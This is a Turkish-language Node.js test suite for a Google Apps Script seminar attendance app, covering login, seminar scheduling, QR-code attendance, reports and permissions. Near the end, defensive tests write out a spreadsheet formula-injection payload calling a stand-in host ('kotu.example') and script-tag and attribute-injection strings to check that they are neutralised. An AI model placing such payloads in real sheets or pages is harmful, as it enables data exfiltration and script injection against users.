/**
 * SeminerYoklama - sunucu tarafı testleri
 *
 * Çalıştırmak için:  node test/seminerTestleri.js
 * Apps Script servislerinin taklidi üzerinde koşar; Google tarafında hiçbir
 * şey değiştirmez.
 */

'use strict';

const assert = require('assert');
const vm = require('vm');
const { ortamOlustur } = require('./appsScriptTaklit');

let toplam = 0;
let basarisiz = 0;

function test(ad, fonksiyon) {
  toplam++;
  try {
    fonksiyon();
    console.log('  ✓ ' + ad);
  } catch (hata) {
    basarisiz++;
    console.log('  ✗ ' + ad);
    console.log('      ' + (hata && hata.message ? hata.message : hata));
  }
}

function baslik(metin) { console.log('\n' + metin); }

/* --------------------------- ortak kurulum --------------------------- */

const { ortam } = ortamOlustur({ dizin: 'seminer' });
const G = (ad) => vm.runInContext(ad, ortam);

const api = G('api');
const kurulumYap = G('kurulumYap');
const kullaniciOlustur_ = G('kullaniciOlustur_');
const satirlariOku_ = G('satirlariOku_');
const satirGuncelle_ = G('satirGuncelle_');
const satirBul_ = G('satirBul_');
const SAYFA = G('SAYFA');

function ok(yanit) {
  assert.ok(yanit.ok, 'Beklenmeyen hata: ' + yanit.mesaj);
  return yanit.veri;
}

function gunEkle(gun) {
  const t = new Date(Date.now() + gun * 86400000);
  const iki = (n) => String(n).padStart(2, '0');
  return t.getFullYear() + '-' + iki(t.getMonth() + 1) + '-' + iki(t.getDate());
}

function saatOnce(saat) {
  const t = new Date(Date.now() - saat * 3600000);
  const iki = (n) => String(n).padStart(2, '0');
  return t.getFullYear() + '-' + iki(t.getMonth() + 1) + '-' + iki(t.getDate()) +
    'T' + iki(t.getHours()) + ':' + iki(t.getMinutes());
}

/* --------------------------- 1. Kurulum ve giriş --------------------------- */

baslik('Kurulum ve giriş');

let egitimToken = null;
let adminToken = null;

test('kurulumYap gerekli sayfaları oluşturur', () => {
  kurulumYap();
  ['Seminerler', 'Katilim', 'Kullanicilar', 'Log', 'Ayarlar'].forEach((ad) => {
    assert.ok(G('tabloAl_()').getSheetByName(ad), ad + ' sayfası yok');
  });
});

test('giriş ve roller çalışıyor', () => {
  kullaniciOlustur_('dr.egitim', 'Dr. Eğitim Sorumlusu', 'egitim', 'Egitim1234', false);
  kullaniciOlustur_('dr.admin', 'Dr. Yönetici', 'admin', 'Yonetici1234', false);

  egitimToken = ok(api({ islem: 'girisYap', veri: { kullaniciAdi: 'dr.egitim', sifre: 'Egitim1234' } })).token;
  adminToken = ok(api({ islem: 'girisYap', veri: { kullaniciAdi: 'dr.admin', sifre: 'Yonetici1234' } })).token;

  assert.ok(egitimToken && adminToken);
  assert.strictEqual(api({ islem: 'seminerListesi', veri: {} }).kod, 'YETKISIZ');
});

/* --------------------------- 2. Seminer kayıtları --------------------------- */

baslik('Seminer kayıtları');

let bugunSeminerId = null;

test('seminer eklenir', () => {
  const sonuc = ok(api({
    islem: 'seminerKaydet',
    token: egitimToken,
    veri: {
      tarih: gunEkle(0),
      baslangicSaati: '08:00',
      bitisSaati: '09:00',
      konu: 'Zor hava yolu yönetimi',
      konusmaci: 'Dr. Ayşe Yılmaz',
      tur: 'Seminer',
      donem: '2026-2027',
      yer: 'Seminer Salonu'
    }
  }));
  assert.ok(sonuc.yeni);
  bugunSeminerId = sonuc.id;
});

test('konusuz veya tarihsiz seminer reddedilir', () => {
  assert.match(api({
    islem: 'seminerKaydet', token: egitimToken, veri: { tarih: gunEkle(1) }
  }).mesaj, /konusu/);

  assert.match(api({
    islem: 'seminerKaydet', token: egitimToken, veri: { konu: 'Konu var tarih yok' }
  }).mesaj, /tarihi/);
});

test('geçersiz tarih ve saat biçimi reddedilir', () => {
  assert.match(api({
    islem: 'seminerKaydet', token: egitimToken,
    veri: { tarih: '14.03.2026', konu: 'Yanlış biçim' }
  }).mesaj, /Geçersiz tarih/);

  assert.match(api({
    islem: 'seminerKaydet', token: egitimToken,
    veri: { tarih: gunEkle(2), baslangicSaati: '8', konu: 'Yanlış saat' }
  }).mesaj, /Geçersiz saat/);
});

test('yeni seminer "Planlandı" durumunda ve yoklaması kapalı başlar', () => {
  const detay = ok(api({ islem: 'seminerDetay', veri: { id: bugunSeminerId }, token: egitimToken }));
  assert.strictEqual(detay.seminer.durum, 'Planlandı');
  assert.strictEqual(detay.seminer.yoklamaAcikMi, false);
  assert.strictEqual(detay.seminer.katilimSayisi, 0);
  assert.strictEqual(detay.seminer.bugunMu, true);
});

/* --------------------------- 3. Toplu program yükleme --------------------------- */

baslik('Toplu program yükleme');

test('farklı tarih biçimleri ve ayırıcılar okunuyor', () => {
  const metin = [
    'Tarih\tSaat\tKonu\tKonuşmacı',
    '05.10.2026\t08:00\tPreoperatif değerlendirme\tDr. Mehmet Kaya',
    '2026-10-08 | 08:00-09:00 | Rejyonal anestezide USG | Dr. Zeynep Demir',
    '12/10/2026;08:00;Sepsiste sıvı yönetimi;Dr. Ali Çetin'
  ].join('\n');

  const onizleme = ok(api({ islem: 'programOnizle', token: egitimToken, veri: { metin: metin } }));
  assert.strictEqual(onizleme.gecerli, 3, 'üç satır da okunmalı');
  assert.strictEqual(onizleme.hatali, 0);
  assert.strictEqual(onizleme.satirlar[0].tarih, '2026-10-05');
  assert.strictEqual(onizleme.satirlar[1].tarih, '2026-10-08');
  assert.strictEqual(onizleme.satirlar[1].bitisSaati, '09:00');
  assert.strictEqual(onizleme.satirlar[2].tarih, '2026-10-12');
  assert.strictEqual(onizleme.satirlar[2].konusmaci, 'Dr. Ali Çetin');
});

test('başlık satırı atlanır, bozuk satır hata olarak işaretlenir', () => {
  const onizleme = ok(api({
    islem: 'programOnizle', token: egitimToken,
    veri: { metin: 'Tarih | Konu\nbozuk satır | Konu\n01.11.2026 | Geçerli konu' }
  }));
  assert.strictEqual(onizleme.gecerli, 1);
  assert.strictEqual(onizleme.hatali, 1);
  assert.match(onizleme.satirlar[0].hata, /Tarih okunamadı/);
});

test('saat sütunu yoksa varsayılan saat kullanılır', () => {
  const onizleme = ok(api({
    islem: 'programOnizle', token: egitimToken,
    veri: { metin: '03.11.2026 | Saatsiz konu | Dr. X' }
  }));
  assert.strictEqual(onizleme.satirlar[0].baslangicSaati, '08:00');
  assert.strictEqual(onizleme.satirlar[0].konu, 'Saatsiz konu');
  assert.strictEqual(onizleme.satirlar[0].konusmaci, 'Dr. X');
});

test('program yüklenir ve sıra numarası tarihe göre verilir', () => {
  const metin = [
    '15.10.2026\t08:00\tİkinci seminer\tDr. B',
    '13.10.2026\t08:00\tBirinci seminer\tDr. A'
  ].join('\n');

  const sonuc = ok(api({
    islem: 'programYukle', token: egitimToken,
    veri: { metin: metin, donem: '2026-2027', tur: 'Seminer' }
  }));
  assert.strictEqual(sonuc.eklenen, 2);

  const liste = ok(api({ islem: 'seminerListesi', veri: { arama: 'seminer' }, token: egitimToken }));
  const birinci = liste.seminerler.find((s) => s.konu === 'Birinci seminer');
  const ikinci = liste.seminerler.find((s) => s.konu === 'İkinci seminer');
  assert.strictEqual(birinci.sira, '1');
  assert.strictEqual(ikinci.sira, '2');
});

test('aynı program iki kez yüklenirse tekrar eklenmez', () => {
  const metin = '13.10.2026\t08:00\tBirinci seminer\tDr. A';
  const sonuc = ok(api({
    islem: 'programYukle', token: egitimToken,
    veri: { metin: metin, donem: '2026-2027' }
  }));
  assert.strictEqual(sonuc.eklenen, 0);
  assert.strictEqual(sonuc.atlanan, 1);
});

test('geçerli satır yoksa yükleme reddedilir', () => {
  assert.match(api({
    islem: 'programYukle', token: egitimToken, veri: { metin: 'bozuk\nsatırlar' }
  }).mesaj, /geçerli satır bulunamadı/);
});

/* --------------------------- 4. Yoklama ve karekod --------------------------- */

baslik('Yoklama ve karekod');

let yoklamaKodu = null;

test('yoklama açılınca kod üretilir ve durum "Yapıldı" olur', () => {
  const sonuc = ok(api({
    islem: 'yoklamaAcKapat', token: egitimToken,
    veri: { seminerId: bugunSeminerId, ac: true }
  }));
  assert.strictEqual(sonuc.yoklamaAcik, true);

  const durum = ok(api({
    islem: 'yoklamaDurumu', token: egitimToken, veri: { seminerId: bugunSeminerId }
  }));
  assert.ok(durum.kod && durum.kod.length === 6, 'altı karakterli kod bekleniyor: ' + durum.kod);
  assert.strictEqual(durum.seminer.durum, 'Yapıldı');
  assert.ok(durum.baglanti.indexOf('?s=') !== -1 && durum.baglanti.indexOf('&k=' + durum.kod) !== -1,
    'bağlantı seminer ve kod içermeli: ' + durum.baglanti);
  yoklamaKodu = durum.kod;
});

test('kodda karıştırılabilecek karakterler kullanılmıyor', () => {
  assert.ok(/^[34679ACDEFGHJKLMNPQRTUVWXY]{6}$/.test(yoklamaKodu),
    'kod alfabesi dışında karakter var: ' + yoklamaKodu);
});

test('katılım ekranı geçerli kodla seminer bilgisini döndürüyor', () => {
  const ekran = ok(api({
    islem: 'katilimEkrani',
    veri: { seminerId: bugunSeminerId, kod: yoklamaKodu }
  }));
  assert.strictEqual(ekran.gecerli, true);
  assert.strictEqual(ekran.seminer.konu, 'Zor hava yolu yönetimi');
  assert.ok(Array.isArray(ekran.alanlar.unvanlar));
});

test('kod küçük harf ve boşlukla girilse de kabul ediliyor', () => {
  const ekran = ok(api({
    islem: 'katilimEkrani',
    veri: { kod: ' ' + yoklamaKodu.toLowerCase() + ' ' }
  }));
  assert.strictEqual(ekran.gecerli, true);
});

test('yanlış kod reddediliyor', () => {
  const ekran = ok(api({ islem: 'katilimEkrani', veri: { kod: 'XXXXXX' } }));
  assert.strictEqual(ekran.gecerli, false);
  assert.match(ekran.mesaj, /geçerli değil/);
});

test('kod doğru ama seminer kimliği farklıysa reddediliyor', () => {
  const ekran = ok(api({
    islem: 'katilimEkrani',
    veri: { seminerId: 'baska-bir-kimlik', kod: yoklamaKodu }
  }));
  assert.strictEqual(ekran.gecerli, false);
  assert.match(ekran.mesaj, /başka bir seminere/);
});

/* --------------------------- 5. Katılım kaydı --------------------------- */

baslik('Katılım kaydı');

test('katılımcı giriş yapmadan kaydolabiliyor', () => {
  const sonuc = ok(api({
    islem: 'katilimKaydet',
    veri: {
      seminerId: bugunSeminerId, kod: yoklamaKodu,
      adSoyad: 'Dr. Ozan Dönmez', unvan: 'Araştırma görevlisi', sicilNo: '12345'
    }
  }));
  assert.strictEqual(sonuc.ok, true);
  assert.strictEqual(sonuc.seminerKonusu, 'Zor hava yolu yönetimi');

  const liste = ok(api({ islem: 'katilimListesi', veri: { seminerId: bugunSeminerId }, token: egitimToken }));
  assert.strictEqual(liste.toplam, 1);
  assert.strictEqual(liste.katilimlar[0].yontem, 'Karekod');
});

test('eksik ad soyad reddediliyor', () => {
  assert.match(api({
    islem: 'katilimKaydet',
    veri: { seminerId: bugunSeminerId, kod: yoklamaKodu, adSoyad: 'Ay' }
  }).mesaj, /Ad soyad/);
});

test('aynı kişi ikinci kez kaydolamıyor', () => {
  const yanit = api({
    islem: 'katilimKaydet',
    veri: {
      seminerId: bugunSeminerId, kod: yoklamaKodu,
      adSoyad: 'Dr. Ozan Dönmez', sicilNo: '12345'
    }
  });
  assert.strictEqual(yanit.ok, false);
  assert.match(yanit.mesaj, /zaten alınmış/);
});

test('mükerrer denetimi sicil numarasına dayanıyor', () => {
  // Aynı sicil, farklı yazılmış ad
  const yanit = api({
    islem: 'katilimKaydet',
    veri: { seminerId: bugunSeminerId, kod: yoklamaKodu, adSoyad: 'OZAN DONMEZ', sicilNo: '12345' }
  });
  assert.strictEqual(yanit.ok, false);

  // Sicilsiz kayıtlarda ad sadeleştirilerek karşılaştırılıyor
  ok(api({
    islem: 'katilimKaydet',
    veri: { seminerId: bugunSeminerId, kod: yoklamaKodu, adSoyad: 'Dr. Elif Şahin' }
  }));
  assert.strictEqual(api({
    islem: 'katilimKaydet',
    veri: { seminerId: bugunSeminerId, kod: yoklamaKodu, adSoyad: 'dr. elif sahin' }
  }).ok, false, 'Türkçe harf farkı aynı kişi sayılmalı');
});

test('sicil zorunlu ayarı uygulanıyor', () => {
  ok(api({ islem: 'ayarKaydet', token: adminToken, veri: { sicilZorunlu: 'evet' } }));
  const yanit = api({
    islem: 'katilimKaydet',
    veri: { seminerId: bugunSeminerId, kod: yoklamaKodu, adSoyad: 'Dr. Sicilsiz Kişi' }
  });
  assert.strictEqual(yanit.ok, false);
  assert.match(yanit.mesaj, /Sicil/);
  ok(api({ islem: 'ayarKaydet', token: adminToken, veri: { sicilZorunlu: 'hayir' } }));
});

test('yoklama kapatılınca kod geçersizleşiyor', () => {
  ok(api({ islem: 'yoklamaAcKapat', token: egitimToken, veri: { seminerId: bugunSeminerId, ac: false } }));
  const ekran = ok(api({ islem: 'katilimEkrani', veri: { kod: yoklamaKodu } }));
  assert.strictEqual(ekran.gecerli, false);

  assert.strictEqual(api({
    islem: 'katilimKaydet',
    veri: { seminerId: bugunSeminerId, kod: yoklamaKodu, adSoyad: 'Dr. Geç Kalan' }
  }).ok, false);
});

test('süresi geçmiş kod kabul edilmiyor', () => {
  ok(api({ islem: 'yoklamaAcKapat', token: egitimToken, veri: { seminerId: bugunSeminerId, ac: true } }));
  const durum = ok(api({ islem: 'yoklamaDurumu', token: egitimToken, veri: { seminerId: bugunSeminerId } }));

  // Kodun üretim zamanını geriye çekerek süresini doldur.
  satirGuncelle_(SAYFA.SEMINER, 'id', bugunSeminerId, { aktifKodZamani: saatOnce(2) });

  const ekran = ok(api({ islem: 'katilimEkrani', veri: { kod: durum.kod } }));
  assert.strictEqual(ekran.gecerli, false, 'iki saat önceki kod hâlâ geçerli sayılıyor');
});

test('ekran kodu yenileme aralığı dolunca yeniliyor', () => {
  const oncekiKod = satirBul_(SAYFA.SEMINER, 'id', bugunSeminerId).aktifKod;
  const durum = ok(api({ islem: 'yoklamaDurumu', token: egitimToken, veri: { seminerId: bugunSeminerId } }));
  assert.notStrictEqual(durum.kod, oncekiKod, 'süresi dolan kod yenilenmeliydi');
  assert.strictEqual(durum.kod.length, 6);
});

test('kod yenilemesi kapalıyken kod sabit kalıyor', () => {
  ok(api({ islem: 'ayarKaydet', token: adminToken, veri: { kodYenilemeSaniye: '0' } }));
  const birinci = ok(api({ islem: 'yoklamaDurumu', token: egitimToken, veri: { seminerId: bugunSeminerId } })).kod;
  satirGuncelle_(SAYFA.SEMINER, 'id', bugunSeminerId, { aktifKodZamani: saatOnce(5) });
  const ikinci = ok(api({ islem: 'yoklamaDurumu', token: egitimToken, veri: { seminerId: bugunSeminerId } })).kod;
  assert.strictEqual(ikinci, birinci, 'yenileme kapalıyken kod değişmemeli');

  const ekran = ok(api({ islem: 'katilimEkrani', veri: { kod: ikinci } }));
  assert.strictEqual(ekran.gecerli, true, 'yenileme kapalıyken kod eskimemelidir');

  ok(api({ islem: 'ayarKaydet', token: adminToken, veri: { kodYenilemeSaniye: '90' } }));
});

test('elle katılım eklemek giriş gerektiriyor', () => {
  assert.strictEqual(api({
    islem: 'katilimElleEkle',
    veri: { seminerId: bugunSeminerId, adSoyad: 'Dr. Telefonsuz' }
  }).kod, 'YETKISIZ');

  const sonuc = ok(api({
    islem: 'katilimElleEkle', token: egitimToken,
    veri: { seminerId: bugunSeminerId, adSoyad: 'Dr. Telefonsuz', unvan: 'Uzman doktor' }
  }));
  assert.strictEqual(sonuc.ok, true);

  const liste = ok(api({ islem: 'katilimListesi', veri: { seminerId: bugunSeminerId }, token: egitimToken }));
  const elle = liste.katilimlar.find((k) => k.adSoyad === 'Dr. Telefonsuz');
  assert.strictEqual(elle.yontem, 'Elle');
  assert.strictEqual(elle.kaydeden, 'dr.egitim');
});

test('katılım silinebiliyor', () => {
  const liste = ok(api({ islem: 'katilimListesi', veri: { seminerId: bugunSeminerId }, token: egitimToken }));
  const hedef = liste.katilimlar.find((k) => k.adSoyad === 'Dr. Telefonsuz');
  ok(api({ islem: 'katilimSil', veri: { id: hedef.id }, token: egitimToken }));

  const sonra = ok(api({ islem: 'katilimListesi', veri: { seminerId: bugunSeminerId }, token: egitimToken }));
  assert.strictEqual(sonra.toplam, liste.toplam - 1);
});

/* --------------------------- 6. Listeleme --------------------------- */

baslik('Seminer listesi');

test('kapsam filtreleri çalışıyor', () => {
  ok(api({
    islem: 'seminerKaydet', token: egitimToken,
    veri: { tarih: gunEkle(-30), konu: 'Geçmiş seminer', donem: '2026-2027' }
  }));
  ok(api({
    islem: 'seminerKaydet', token: egitimToken,
    veri: { tarih: gunEkle(7), konu: 'Gelecek seminer', donem: '2026-2027' }
  }));

  const bugunkuler = ok(api({ islem: 'seminerListesi', veri: { kapsam: 'bugun' }, token: egitimToken }));
  assert.ok(bugunkuler.seminerler.every((s) => s.bugunMu));
  assert.strictEqual(bugunkuler.seminerler.length, 1);

  const gecmis = ok(api({ islem: 'seminerListesi', veri: { kapsam: 'gecmis' }, token: egitimToken }));
  assert.ok(gecmis.seminerler.some((s) => s.konu === 'Geçmiş seminer'));
  assert.ok(!gecmis.seminerler.some((s) => s.konu === 'Gelecek seminer'));

  const yaklasan = ok(api({ islem: 'seminerListesi', veri: { kapsam: 'yaklasan' }, token: egitimToken }));
  assert.ok(yaklasan.seminerler.some((s) => s.konu === 'Gelecek seminer'));
});

test('arama Türkçe harflerden etkilenmiyor', () => {
  ['hava yolu', 'HAVA YOLU', 'zor hava'].forEach((terim) => {
    const sonuc = ok(api({ islem: 'seminerListesi', veri: { arama: terim }, token: egitimToken }));
    assert.ok(sonuc.seminerler.length >= 1, '"' + terim + '" bulunamadı');
  });
});

test('dönem filtresi uygulanıyor', () => {
  const sonuc = ok(api({ islem: 'seminerListesi', veri: { donem: '2026-2027' }, token: egitimToken }));
  assert.ok(sonuc.seminerler.every((s) => s.donem === '2026-2027'));
  assert.ok(sonuc.seminerler.length >= 4);
});

test('liste tarihe göre sıralı', () => {
  const sonuc = ok(api({ islem: 'seminerListesi', veri: {}, token: egitimToken }));
  for (let i = 1; i < sonuc.seminerler.length; i++) {
    assert.ok(sonuc.seminerler[i - 1].tarih <= sonuc.seminerler[i].tarih);
  }
});

test('katılımı olan semineri yalnızca yönetici silebiliyor', () => {
  const yanit = api({ islem: 'seminerSil', veri: { id: bugunSeminerId }, token: egitimToken });
  assert.strictEqual(yanit.ok, false);
  assert.match(yanit.mesaj, /yalnızca yönetici/);
});

/* --------------------------- 7. Raporlar --------------------------- */

baslik('Raporlar ve dışa aktarım');

test('rapor özeti tutarlı', () => {
  const rapor = ok(api({ islem: 'rapor', veri: { donem: '2026-2027' }, token: egitimToken }));
  assert.ok(rapor.ozet.toplamSeminer >= 5);
  assert.strictEqual(rapor.ozet.toplamKatilim, 2, 'iki katılımcı kalmalı');
  assert.strictEqual(rapor.ozet.kisiSayisi, 2);
});

test('kişi bazlı devam yüzdesi hesaplanıyor', () => {
  const rapor = ok(api({ islem: 'rapor', veri: { donem: '2026-2027' }, token: egitimToken }));
  const kisi = rapor.kisiler.find((k) => k.adSoyad === 'Dr. Ozan Dönmez');
  assert.ok(kisi, 'kişi raporda yok');
  assert.strictEqual(kisi.katilim, 1);
  assert.ok(kisi.yuzde > 0 && kisi.yuzde <= 100, 'yüzde: ' + kisi.yuzde);
});

test('katılım dışa aktarımı satır üretiyor', () => {
  const veri = ok(api({ islem: 'disaAktar', veri: { tur: 'katilim' }, token: egitimToken }));
  assert.ok(veri.kolonlar.includes('adSoyad'));
  assert.strictEqual(veri.satirlar.length, 2);
  assert.strictEqual(veri.satirlar[0].length, veri.kolonlar.length);
});

test('devam çizelgesi kişi x seminer matrisi üretiyor', () => {
  const veri = ok(api({ islem: 'disaAktar', veri: { tur: 'cizelge', donem: '2026-2027' }, token: egitimToken }));
  assert.strictEqual(veri.kolonlar[0], 'adSoyad');
  assert.ok(veri.kolonlar.length > 4, 'seminer sütunları eklenmeli');
  assert.strictEqual(veri.satirlar.length, 2);
  const isaretSayisi = veri.satirlar[0].filter((h) => h === 'X').length;
  assert.strictEqual(isaretSayisi, 1);
});

test('seminer dışa aktarımı katılım sayısını içeriyor', () => {
  const veri = ok(api({ islem: 'disaAktar', veri: { tur: 'seminer' }, token: egitimToken }));
  assert.ok(veri.kolonlar.includes('katilimSayisi'));
  assert.ok(veri.satirlar.length >= 5);
});

/* --------------------------- 8. Yetki --------------------------- */

baslik('Yetkilendirme');

test('eğitim rolü yönetici işlemlerine erişemiyor', () => {
  assert.strictEqual(api({ islem: 'kullaniciListele', veri: {}, token: egitimToken }).kod, 'YASAK');
  assert.strictEqual(api({ islem: 'ayarKaydet', veri: {}, token: egitimToken }).kod, 'YASAK');
});

test('katılımcı işlemleri token istemiyor, diğerleri istiyor', () => {
  assert.strictEqual(api({ islem: 'sunucuBilgisi', veri: {} }).ok, true);
  assert.strictEqual(api({ islem: 'katilimEkrani', veri: { kod: 'XXXXXX' } }).ok, true);
  assert.strictEqual(api({ islem: 'seminerKaydet', veri: {} }).kod, 'YETKISIZ');
  assert.strictEqual(api({ islem: 'yoklamaDurumu', veri: {} }).kod, 'YETKISIZ');
  assert.strictEqual(api({ islem: 'disaAktar', veri: {} }).kod, 'YETKISIZ');
});

test('bilinmeyen işlem reddediliyor', () => {
  assert.match(api({ islem: 'tumKatilimlariSil', veri: {}, token: adminToken }).mesaj, /Bilinmeyen işlem/);
});

test('formül enjeksiyonu katılımcı adında da etkisizleşiyor', () => {
  ok(api({ islem: 'yoklamaAcKapat', token: egitimToken, veri: { seminerId: bugunSeminerId, ac: true } }));
  const kod = ok(api({ islem: 'yoklamaDurumu', token: egitimToken, veri: { seminerId: bugunSeminerId } })).kod;

  const zararli = '=IMPORTXML("http://kotu.example","//x")';
  ok(api({
    islem: 'katilimKaydet',
    veri: { seminerId: bugunSeminerId, kod: kod, adSoyad: zararli + ' Deneme' }
  }));

  const sayfa = G('tabloAl_()').getSheetByName(SAYFA.KATILIM);
  const basliklar = sayfa.getRange(1, 1, 1, sayfa.getLastColumn()).getValues()[0];
  const kolon = basliklar.indexOf('adSoyad') + 1;
  const satirlar = satirlariOku_(SAYFA.KATILIM);
  const hedef = satirlar.find((s) => s.adSoyad.indexOf('IMPORTXML') !== -1);
  const ham = sayfa.getRange(hedef._satir, kolon, 1, 1).getValues()[0][0];
  assert.ok(ham.startsWith("'"), 'formül metne zorlanmamış: ' + ham);
});


test('URL parametreleri sayfaya gömülmeden önce süzülüyor', () => {
  const kimlikSuz_ = G('kimlikSuz_');
  const kodSuz_ = G('kodSuz_');

  // Tırnak, ters bölü ve etiket karakterleri elenmeli.
  assert.strictEqual(kimlikSuz_('abc-123'), 'abc-123');
  assert.strictEqual(kimlikSuz_('\'"</script><script>kotu()'), 'scriptscriptkotu');
  assert.strictEqual(kodSuz_('a3f9-km'), 'a3f9km');
  assert.strictEqual(kodSuz_("' onload='x"), 'onloadx');
  assert.ok(kimlikSuz_('x'.repeat(200)).length <= 60);
  assert.ok(kodSuz_('9'.repeat(50)).length <= 12);
});

test('doGet yönetim ve katılım sayfalarını ayırıyor', () => {
  const doGet = G('doGet');
  // Taklit HtmlService nesne döndürür; burada sadece hatasız çalıştığı doğrulanır.
  assert.doesNotThrow(() => doGet({ parameter: { yonetim: '1' } }));
  assert.doesNotThrow(() => doGet({ parameter: { s: 'abc', k: 'A3F9KM' } }));
  assert.doesNotThrow(() => doGet({}));
  assert.doesNotThrow(() => doGet());
});

/* --------------------------- sonuç --------------------------- */

console.log('\n' + '-'.repeat(46));
if (basarisiz === 0) {
  console.log(toplam + ' testin tamamı başarılı.');
} else {
  console.log(toplam + ' testten ' + basarisiz + ' tanesi başarısız.');
}
process.exit(basarisiz === 0 ? 0 : 1);
